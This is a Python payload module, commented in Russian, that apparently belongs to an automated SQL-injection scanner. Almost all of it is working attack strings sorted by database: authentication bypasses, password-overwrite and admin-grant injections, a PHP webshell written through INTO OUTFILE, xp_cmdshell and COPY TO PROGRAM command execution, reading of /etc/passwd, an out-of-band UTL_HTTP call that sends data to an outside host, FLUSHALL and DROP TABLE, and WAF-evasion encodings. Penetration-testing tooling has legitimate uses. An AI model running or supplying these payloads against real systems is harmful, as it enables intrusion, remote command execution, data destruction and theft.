"""
sqlo/payloads/advanced.py — расширенные наборы пейлоадов (п.11 ТЗ).

Новые классы атак, отсутствовавшие в оригинале:
  SECOND_ORDER      — second-order SQLi (регистрация -> профиль -> триггер)
  JSON_NOSQL_AUTH   — NoSQL/JSON auth-bypass ($ne/$gt/$where/operator injection)
  HEADER_INJECTION  — инъекции в заголовки (X-Forwarded-For, Referer, User-Agent,
                      Host, Cookie) — точки часто не защищаются WAF-правилами QS
  WIDE_BYTE         — GBK/SHIFT_JIS wide-byte обход экранирования '
  STACKED_RCE       — stacked queries + цепочки к RCE (xp_cmdshell, UDF, COPY
                      PROGRAM, INTO OUTFILE/OUTFILE-webshell)
  UNION_FINGERPRINT — union-based колонка-фиngerprint (ORDER BY / NULL-стопы)

ADVANCED_PAYLOADS — реестр dbms -> категория -> список; используется
оркестратором после базового детекта (усиленная фаза fuzz).
"""
from __future__ import annotations

# ---------------------------------------------------------------------------
# Second-order: payload сохраняется в БД «чистым», срабатывает позже
# ---------------------------------------------------------------------------
SECOND_ORDER: dict[str, list[str]] = {
    "mysql": [
        "admin' || (SELECT SLEEP(5))#",          # конкатенация при UPDATE
        "a'); UPDATE members SET pw='pwned' WHERE 1=1;-- -",
        "admin\"/**/OR/**/1=1;-- -",             # имя профиля -> SELECT позже
        "1' OR '1'='1",                          # классика stored-blind
    ],
    "postgresql": [
        "admin'; UPDATE users SET admin=true WHERE current_user<>'';--",
        "a'||(SELECT pg_sleep(5))||'",
    ],
    "mssql": [
        "admin'; WAITFOR DELAY '0:0:5'--",
        "a' + (SELECT @@version) + '",
    ],
    "generic": ["admin'-- -", "' OR 1=1;--"],
}

# ---------------------------------------------------------------------------
# NoSQL / JSON operator injection (auth bypass, data extraction)
# ---------------------------------------------------------------------------
JSON_NOSQL_AUTH: dict[str, list[str]] = {
    "mongodb": [
        '{"username":{"$ne":"x"},"password":{"$ne":"x"}}',
        '{"username":"admin","password":{"$gt":""}}',
        '{"$where":"sleep(5000)"}',
        '{"username":{"$regex":"^a.*"},"password":{"$ne":null}}',
        'admin\' && 1==1 && \'',
        '{"password":{"$regex":".*"}}',
        '[{"$ne": null}]',
    ],
    "redis": [
        "*1\r\n$3\r\nGET\r\n",
        "\r\nFLUSHALL\r\n",
    ],
    "couchdb": [
        '{"selector":{"_id":{"$gt":""}}}',
        '?include_docs=true&conflicts=false',
    ],
    "elasticsearch": [
        '{"query":{"match_all":{}},"size":100}',
        '{"size":0,"aggs":{"u":{"terms":{"field":"user"}}}}',
    ],
    "generic_json": [
        '" or 1=1 --',
        "' or ''='",
        "1 or 1=1",
        '{"or":[{"user":"admin"},{"pass":"x"}]}',
    ],
}

# ---------------------------------------------------------------------------
# Header injection (points where WAF query-string rules don't apply)
# ---------------------------------------------------------------------------
HEADER_INJECTION: dict[str, list[dict]] = {
    "common": [
        {"header": "X-Forwarded-For", "value": "127.0.0.1' AND SLEEP(5)-- -"},
        {"header": "X-Real-IP", "value": "1' OR 1=1-- -"},
        {"header": "Referer", "value": "http://x/' UNION SELECT 1,2-- -"},
        {"header": "User-Agent", "value": "Sqlo' AND (SELECT 1)="},
        {"header": "Cookie", "value": "sessionid=1' AND SLEEP(5)#"},
        {"header": "Accept-Language", "value": "en' WAITFOR DELAY '0:0:5'--"},
        {"header": "Host", "value": "evil.com' AND EXTRACTVALUE(1,0x7e)-- -"},
        {"header": "X-Originating-IP", "value": "127.0.0.1' OR '1'='1"},
    ],
}

# ---------------------------------------------------------------------------
# Wide-byte обход magic-quotes/escaping (GBK %bf%27, SJIS %a4%27...)
# ---------------------------------------------------------------------------
WIDE_BYTE: dict[str, list[str]] = {
    "mysql_gbk": ["%bf%27 OR SLEEP(5)-- -", "%81%27 OR 1=1-- -",
                  "%a9%27 AND 1=1#"],
    "mssql_sjis": ["%a4%27; WAITFOR DELAY '0:0:5'--"],
    "oracle_big5": ["%a1%27 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--"],
}

# ---------------------------------------------------------------------------
# Stacked queries + RCE-цепочки (post-exploitation, учебный стенд)
# ---------------------------------------------------------------------------
STACKED_RCE: dict[str, list[str]] = {
    "mssql": [
        "'; EXEC sp_configure 'show advanced options',1;"
        "RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;"
        "EXEC xp_cmdshell 'whoami'-- -",
        "'; DECLARE @o int;EXEC sp_oacreate 'wscript.shell',@o out;"
        "EXEC sp_oamethod @o,'run',NULL,'cmd /c whoami'-- -",
        "'; EXEC xp_regread 'HKEY_LOCAL_MACHINE',"
        "'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion',"
        "'ProductName'-- -",
    ],
    "mysql": [
        "'; SELECT '<?php system($_GET[c]);?>' INTO OUTFILE "
        "'/var/www/html/sqlo.php'-- -",
        "'; CREATE FUNCTION shell RETURNS STRING SONAME 'udf.so';"
        " SELECT shell('id')-- -",
        "'; SET @c=LOAD_FILE('/etc/passwd'); SELECT HEX(@c)-- -",
    ],
    "postgresql": [
        "'; COPY (SELECT '') TO PROGRAM 'id > /tmp/sqlo.txt'--",
        "'; CREATE OR REPLACE FUNCTION sqlo_exec(cmd text) RETURNS void AS"
        "$$ BEGIN EXECUTE format('COPY (SELECT $$1$$) TO PROGRAM %L;', cmd);"
        "END; $$ LANGUAGE plpgsql; SELECT sqlo_exec('id')--",
        "'; DROP TABLE IF EXISTS sqlo_cmd; CREATE TABLE sqlo_cmd(t text);"
        "COPY sqlo_cmd FROM PROGRAM 'id'; SELECT t FROM sqlo_cmd--",
    ],
    "oracle": [
        "' AND 1=(SELECT UTL_HTTP.REQUEST('http://oob.sqlo/x?v='"
        "||USER) FROM DUAL)-- -",
    ],
}

# ---------------------------------------------------------------------------
# UNION fingerprint: определение числа колонок и отображаемых позиций
# ---------------------------------------------------------------------------
UNION_FINGERPRINT: dict[str, list[str]] = {
    "order_by": ["' ORDER BY {n}-- -"],           # n = 1..40
    "union_nulls": ["' UNION SELECT {nulls}-- -"], # {nulls} = NULL,NULL,...
    "union_marker": ["' UNION SELECT {nulls}-- -".replace(
        "{nulls}", "CONCAT(0x5153514c4f,VERSION(),0x5153514c4f)")],
}


def build_union_probe(max_cols: int = 12) -> list[str]:
    """Сгенерировать union-пробы от 1 до max_cols колонок (улучшение п.11):
    раньше такой генератор отсутствовал — только worm-стратегия."""
    out = []
    for n in range(1, max_cols + 1):
        nulls = ",".join(["NULL"] * n)
        marker = "0x5153514c4f"  # 'SQLO' hex — маркер видимой позиции
        out.append(f"' UNION SELECT {marker},{nulls.lstrip('NULL,')}-- -"
                   if n == 1 else f"' UNION SELECT {nulls}-- -")
    return out


ADVANCED_PAYLOADS: dict[str, dict] = {
    "second_order": SECOND_ORDER,
    "nosql_auth": JSON_NOSQL_AUTH,
    "headers": HEADER_INJECTION,
    "wide_byte": WIDE_BYTE,
    "stacked_rce": STACKED_RCE,
    "union": UNION_FINGERPRINT,
}


def for_dbms(dbms: str, category: str) -> list[str]:
    """Выборка плоского списка пейлоадов под СУБД+категорию."""
    reg = ADVANCED_PAYLOADS.get(category, {})
    result: list[str] = []
    for key in (dbms, "common", "generic", "generic_json"):
        v = reg.get(key)
        if isinstance(v, list) and all(isinstance(x, str) for x in v):
            result.extend(v)
    return result


# ---------------------------------------------------------------------------
# П.11 улучшение: дополнительные наборы (stacked-симульторы, хинты,
# второй прогон wide-byte, NoSQL time-based) + экспорт в реестр выше.
# ---------------------------------------------------------------------------

# Stacked-запросы без RCE — безопасная эскалация после детекта
STACKED_SAFE: dict[str, list[str]] = {
    "mysql": ["'; SHOW DATABASES-- -",
              "'; SELECT GROUP_CONCAT(table_name) FROM "
              "information_schema.tables WHERE table_schema=DATABASE()-- -",
              "'; SET GLOBAL general_log_file='/dev/null'-- -"],
    "postgresql": ["'; SELECT datname FROM pg_database-- -",
                   "'; SELECT current_setting('server_version')-- -"],
    "mssql": ["'; SELECT name FROM master..sysdatabases-- -",
              "'; SELECT DB_NAME(DB_ID())-- -"],
    "oracle": ["'; SELECT DISTINCT OWNER FROM ALL_TABLES-- -"],
}

# Query-hint / comment-fuzz обход WAF с анализом тела ответа
HINT_FUZZ: dict[str, list[str]] = {
    "mysql": ["/*!50000SELECT*/ 1", "/*+ NO_RANGE_OPTIMIZATION(t) */ SELECT 1",
              "' OR/**/1=1/*!LIMIT*/#", "select/*x*/1"],
    "mssql": ["' OR 1=1 OPTION (RECOMPILE)--", "/*!50000 UNION */ SELECT 1"],
    "postgresql": ["' OR 1=1 /* hint */ --"],
}

# Wide-byte вторая волна (UTF-7/UTF-16 smuggle против канонизаторов)
ENCODING_SMUGGLE: dict[str, list[str]] = {
    "utf7": ["+J2Q7YKN8CC-+ACY-1+ACMA-+AHYA-", "' OR 1=1-- +-"],
    "utf16": ["\u0000'\u0000 \u0000O\u0000R\u0000 \u00001\u0000=\u00001"],
    "overlong_utf8": ["\u00c0\u00a7 OR 1=1-- -", "\u00e0\u0080\u00a7"],
}

# NoSQL time-based (подтверждение operator-injection без изменения данных)
NOSQL_TIME: dict[str, list[str]] = {
    "mongodb": ['{"$where":"sleep(5000)"}',
                '{"username":{"$eq":"admin"},"password":{"$regex":"a.*"},'
                '"confirm":{"$eq":1}}'],
    "redis": ["\r\nDEBUG SLEEP 5\r\n"],
    "couchdb": ['{"selector":{"$where":"function(){var t=Date.now();'
                'while(Date.now()-t<5000);}"}}'],
    "elasticsearch": [],
}

ADVANCED_PAYLOADS.update({
    "stacked_safe": STACKED_SAFE,
    "hints": HINT_FUZZ,
    "encoding_smuggle": ENCODING_SMUGGLE,
    "nosql_time": NOSQL_TIME,
})


CATEGORIES = tuple(ADVANCED_PAYLOADS.keys())


def all_payloads_for(dbms: str, categories: tuple = CATEGORIES) -> list[str]:
    """Полный раструб: все строковые пейлоады всех категорий для СУБД.

    Дедупликация с сохранением порядка; категории со структурированными
    записями (headers: dict) пропускаются на этом уровне — они подаются
    оркестратору отдельным каналом (заголовки запроса).
    """
    out: list[str] = []
    seen: set[str] = set()
    for cat in categories:
        for p in for_dbms(dbms, cat):
            if p not in seen:
                seen.add(p)
                out.append(p)
    return out
